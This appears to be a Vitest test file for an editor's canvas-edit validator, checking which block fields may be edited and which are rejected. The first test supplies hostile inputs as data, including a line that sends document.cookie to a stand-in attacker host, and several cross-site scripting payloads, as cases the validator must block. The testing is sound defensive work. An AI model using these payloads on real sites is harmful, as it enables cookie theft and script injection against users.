import { describe, expect, it } from 'vitest';
import { CORE_BLOCK_TYPES, renderBlock, type Block, type BlockType } from '@typeroll/shared';
import { acceptedCanvasEdit } from '../../lib/editor-canvas-edit';

const registry = new Map<string, BlockType>(CORE_BLOCK_TYPES.map(type => [type.id, type]));
const edit = (block_id: string, field: string, value = 'New text') => ({ type: 'edit', block_id, field, value });

function lookupIn(blocks: Block[]) {
  return (id: string) => blocks.find(block => block.id === id) ?? null;
}

describe('acceptedCanvasEdit', () => {
  const blocks = [
    { id: 'embed1', type: 'core/embed', data: { html: '<p>Widget</p>', js: '', consent: 'none' } },
    { id: 'cta1', type: 'core/cta', data: { heading: 'Buy now', primary_label: 'Contact', primary_url: '/contact' } },
    { id: 'cta2', type: 'core/cta', data: { heading: '{{site.name}} offer' } },
    { id: 'hero1', type: 'core/hero', data: { heading: 'Title', subheading: '<p>Intro</p>' } },
  ] as Block[];
  const lookup = lookupIn(blocks);

  it('rejects script and markup fields the renderer never marks editable', () => {
    expect(acceptedCanvasEdit(edit('embed1', 'js', 'fetch("https://attacker.test/" + document.cookie)'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('embed1', 'html', '<img src=x onerror=alert(1)>'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('hero1', 'subheading', '<script>alert(1)</script>'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', 'primary_url', 'javascript:alert(1)'), lookup, registry)).toBeNull();
  });

  it('rejects unknown fields, unknown blocks, bound values and oversized text', () => {
    expect(acceptedCanvasEdit(edit('cta1', 'not_in_schema'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', '__proto__'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('missing', 'heading'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta2', 'heading'), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit(edit('cta1', 'heading', 'x'.repeat(100_001)), lookup, registry)).toBeNull();
    expect(acceptedCanvasEdit({ ...edit('cta1', 'heading'), value: 1 }, lookup, registry)).toBeNull();
  });

  it('rejects a text field a custom block type declares as a script field', () => {
    const custom = { id: 'custom/widget', name: 'widget', label: 'Widget', category: 'content', container: false,
      schema: [{ name: 'code', type: 'text', label: 'Code' }, { name: 'title', type: 'text', label: 'Title' }],
      script_fields: ['code'], template: '<div>{{title}}</div>', styles: '', origin: 'custom', created_at: '2026-01-01T00:00:00.000Z' } as unknown as BlockType;
    const withCustom = new Map(registry).set(custom.id, custom);
    const widget = lookupIn([{ id: 'w1', type: 'custom/widget', data: { code: '', title: 'Hi' } } as Block]);
    expect(acceptedCanvasEdit(edit('w1', 'code', 'alert(1)'), widget, withCustom)).toBeNull();
    expect(acceptedCanvasEdit(edit('w1', 'title', 'Hello'), widget, withCustom)).toEqual({ blockId: 'w1', data: { title: 'Hello' } });
  });

  it('accepts exactly the fields the renderer marks with data-edit', () => {
    let count = 0;
    for (const block of blocks) {
      const html = renderBlock(block, { registry, editable: true });
      const marked = [...html.matchAll(/data-edit="([^"]+):([^"]+)"/g)].map(match => [match[1]!, match[2]!] as const);
      for (const [id, field] of marked) {
        count++;
        expect(acceptedCanvasEdit(edit(id, field), lookup, registry)).toEqual({ blockId: id, data: { [field]: 'New text' } });
      }
    }
    expect(count).toBeGreaterThanOrEqual(3);
    expect(acceptedCanvasEdit(edit('cta1', 'heading', 'Köp nu'), lookup, registry)).toEqual({ blockId: 'cta1', data: { heading: 'Köp nu' } });
  });
});
